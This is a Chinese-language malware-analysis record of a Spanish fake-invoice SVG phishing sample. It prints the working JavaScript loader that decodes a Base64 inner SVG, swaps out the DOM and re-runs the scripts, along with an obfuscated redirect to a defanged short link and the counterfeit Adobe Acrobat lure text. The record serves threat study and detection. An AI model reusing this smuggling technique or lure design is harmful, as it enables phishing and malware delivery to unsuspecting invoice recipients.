# [sample] 西班牙语假账单发票 FACTURA DE COBRO.svg 嵌套 SVG Base64 整树 DOM 替换与实体混淆跳转样本（60bd033d）

* **攻击类型**：其他用户行为诱骗（Web SVG 嵌套走私与高仿 PDF 预览界面诱导下载） · 外层 SVG 以 `loading image...` 占位并将 `7,490` 字节内层 SVG 藏匿于 `type="application/octet-stream"` 数据脚本标签中，加载后清空外层 DOM 树并重建内层 SVG 与执行脚本，借高仿 `Adobe Acrobat Reader` 发票预览界面触发短链跳转下载恶意 ZIP
* **活跃时间与地区**：2026-01-13 首次捕获（MalwareBazaar，原始交付文件名登记为 `FACTURA DE COBRO.svg`） · 面向西班牙语商业与财务账单受众；原档案未披露具体受害规模与涉案金额
* **涉事软件与样本**：
  * **诱饵样本与体积**：原始关联文件名 `FACTURA DE COBRO.svg`（体积 `11,202` 字节；内含 Base64 编码的 `7,490` 字节二层 SVG）
  * **仿冒品牌与界面标识**：`Adobe Acrobat Reader` / `Adobe PDF`（伪造版本号 `24.001.30225`、模拟文件名 `factura_123456789.pdf`）
  * **恶意家族与归属**：`SVG-Nested-DOM-Smuggling`（原档案关联父级事件归属 `StrelaStealer`）
  * **内层重定向短链（已去活）**：`hxxps://ja[.]cat/kangc8`（在 Base64 解码后的内层 `<script>` 中以十进制/十六进制 HTML 实体混淆存储：`&#104;ttps://&#x6A;a[.]cat/kangc8`）
  * **SHA-256**：`60bd033d7e7366867fd992daa519609a5096e50cce53d4beca820993e369c8d4`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/SVG-Nested-DOM-Smuggling_60bd033d7e73_60bd033d7e7366867fd992daa519609a5096e50cce53d4beca820993e369c8d4.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/SVG-Nested-DOM-Smuggling_60bd033d7e736686.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：西班牙语催款发票 SVG 附件投递与外层极简加载占位

* **行为序列与强迫交互**：
  1. 攻击者以西班牙语催款发票（`FACTURA DE COBRO.svg`）为名向目标投递矢量图附件，借 `.svg` 格式避开常规可执行体与文档附件扫描。
  2. 受害者在浏览器中打开该文件时，外层 SVG 仅包含白色背景矩形与居中灰色静态占位文字 `"loading image..."`，而长达 `7.49 KB` 的真实二阶段界面被编码为 Base64 字符串藏匿在 `<script id="b64" type="application/octet-stream">` 数据块中。
* **真实诱骗原话 / 界面文案**：

> **【外层 SVG 初始占位界面文案（提取自本地实样源码）】**
> * `"loading image..."`（英语，外层 `<text>` 占位提示：“正在加载图像……”）

#### 阶段 2：DOM 整树清空替换并重构内层高仿 Adobe Acrobat Reader 界面

* **行为序列与强迫交互**：
  1. 外层尾部内联 `<script><![CDATA[...]]></script>` 读取 `#b64` 节点文本，依次调用 `atob()` 与 `TextDecoder` 解码出完整的 `7,490` 字节内层 SVG 文档，并交由 `DOMParser.parseFromString(..., "image/svg+xml")` 解析为独立 XML DOM 树。
  2. 脚本随即循环移除当前 `document.documentElement` 下的全部外层节点，通过 `document.importNode(child, true)` 将内层 SVG 视觉树完整导入当前文档。
  3. 替换后的矢量画布高仿 `Adobe Acrobat Reader` 菜单栏、工具栏、地址栏（`factura_123456789.pdf`）、红色 `Adobe PDF` 徽标（`24.001.30225`）及高斯模糊背景发票预览区，在前景中央以醒目红色行动号召与标题引导受害者下载/查看已生成的发票文档。
* **真实诱骗原话 / 界面文案**：

> **【内层 SVG 高仿 Adobe PDF 发票界面文案（Base64 解码并还原 HTML 实体后实测）】**
> * `"Factura no disponible"`（西班牙语，内层 `<title>` 标签：“发票不可用”）
> * `"Aviso profesional estilo PDF indicando que la vista previa no está disponible."`（西班牙语，无障碍描述 `<desc>`：“PDF 风格专业提示，表明预览不可用。”）
> * `"Adobe Acrobat Reader"` / `"Adobe PDF"` / `"24.001.30225"`（伪造阅读器菜单栏、红色徽标与版本号）
> * `"factura_123456789.pdf"`（地址栏伪造文件名）
> * `"Factura Generada"`（西班牙语，主标题：“发票已生成”）
> * `"Descargar Documento Generado."`（西班牙语，副标题：“下载已生成的文档。”）
> * `"Revise el documento Generado"`（西班牙语，红色提示语：“请查阅已生成的文档”）
> * `"Abrir ZIP"`（西班牙语，可点击区域标题：“打开 ZIP”）
> * `"Haz clic para descargar o abrir el archivo ZIP con la factura."`（西班牙语，可点击区域说明：“点击下载或打开包含发票的 ZIP 压缩包。”）

#### 阶段 3：SVG 命名空间 `<script>` 节点复活与短链重定向投递

* **行为序列与强迫交互**：
  1. 由于通过 `importNode` 插入的 `<script>` 节点默认不会重新执行，外层脚本遍历 `newDoc.querySelectorAll('script')`，使用 `document.createElementNS("http://www.w3.org/2000/svg", "script")` 重建脚本节点并追加至当前根节点，使内层嵌套脚本在整树替换后立即激活运行。
  2. 复活后的内层 `<script>` 执行带 HTML 实体混淆的地址赋值，将当前页面自动跳转至加泰罗尼亚短链 `hxxps://ja[.]cat/kangc8`（同时点击区域 `<a class="link-area">` 也覆盖了透明热区），借此投递下游恶意 ZIP 或凭据钓鱼页（远端短链实时响应体未包含在本地单文件样本中）。
* **真实诱骗原话 / 界面文案**：原文未披露跳往远端短链后的下游页面话术。

---

### 真实样本静态逆向与代码对抗特征

* **`application/octet-stream` 数据容器藏匿与混合 HTML 实体混淆**：
  * 外层通过非标准脚本类型 `type="application/octet-stream"` 规避针对常规可执行 JS 块的静态抽取，并将内层文本及 URL 关键字符拆分编码为十进制/十六进制混合实体（例如 `F&#97;ctur&#x61;`、`&#104;ttps://&#x6A;a.cat/kangc8`）：
```xml
<!-- 外层 SVG 占位与 Base64 数据容器结构 -->
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 800 600">
  <rect width="100%" height="100%" fill="#fff"/>
  <text x="400" y="300" font-family="sans-serif" text-anchor="middle" fill="#666">loading image...</text>
  <script id="b64" type="application/octet-stream">CjxzdmcgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIg...<省略 7,490 字节内层 SVG Base64>...</script>
```
* **DOM 整树替换与 `createElementNS` 脚本复活机理**：
  * 外层脚本清空根节点并重新创建 SVG 命名空间脚本标签以激活内层实体混淆跳转（以下 URL 已去活）：
```javascript
const newDoc = new DOMParser().parseFromString(decoded, "image/svg+xml");
const current = document.documentElement;
while (current.firstChild) current.removeChild(current.firstChild);
for (const child of Array.from(newDoc.documentElement.childNodes)) {
  current.appendChild(document.importNode(child, true));
}
newDoc.querySelectorAll('script').forEach(scr => {
  const sc = document.createElementNS("http://www.w3.org/2000/svg", "script");
  if (scr.textContent) sc.textContent = scr.textContent;
  current.appendChild(sc);
});
// 解码后内层 <script> 实体还原内容（已去活）：location.href='hxxps://ja[.]cat/kangc8';
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原样本归档记录及本地落盘 SVG 实样 Base64 解码与实体还原分析整理）。
* **真实下载样本**：
  * **来源池与元数据**：`live_malwarebazaar` · 家族 `SVG-Nested-DOM-Smuggling` · 原档案关联文件名 `FACTURA DE COBRO.svg`（首次捕获 `2026-01-13`）
  * **SHA-256**：`60bd033d7e7366867fd992daa519609a5096e50cce53d4beca820993e369c8d4`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/SVG-Nested-DOM-Smuggling_60bd033d7e73_60bd033d7e7366867fd992daa519609a5096e50cce53d4beca820993e369c8d4.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/SVG-Nested-DOM-Smuggling_60bd033d7e736686.svg`
  * **本地历史归档路径**：[60bd033d7e7366867fd992daa519609a5096e50cce53d4beca820993e369c8d4.svg](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/60bd033d7e736686/60bd033d7e7366867fd992daa519609a5096e50cce53d4beca820993e369c8d4.svg)
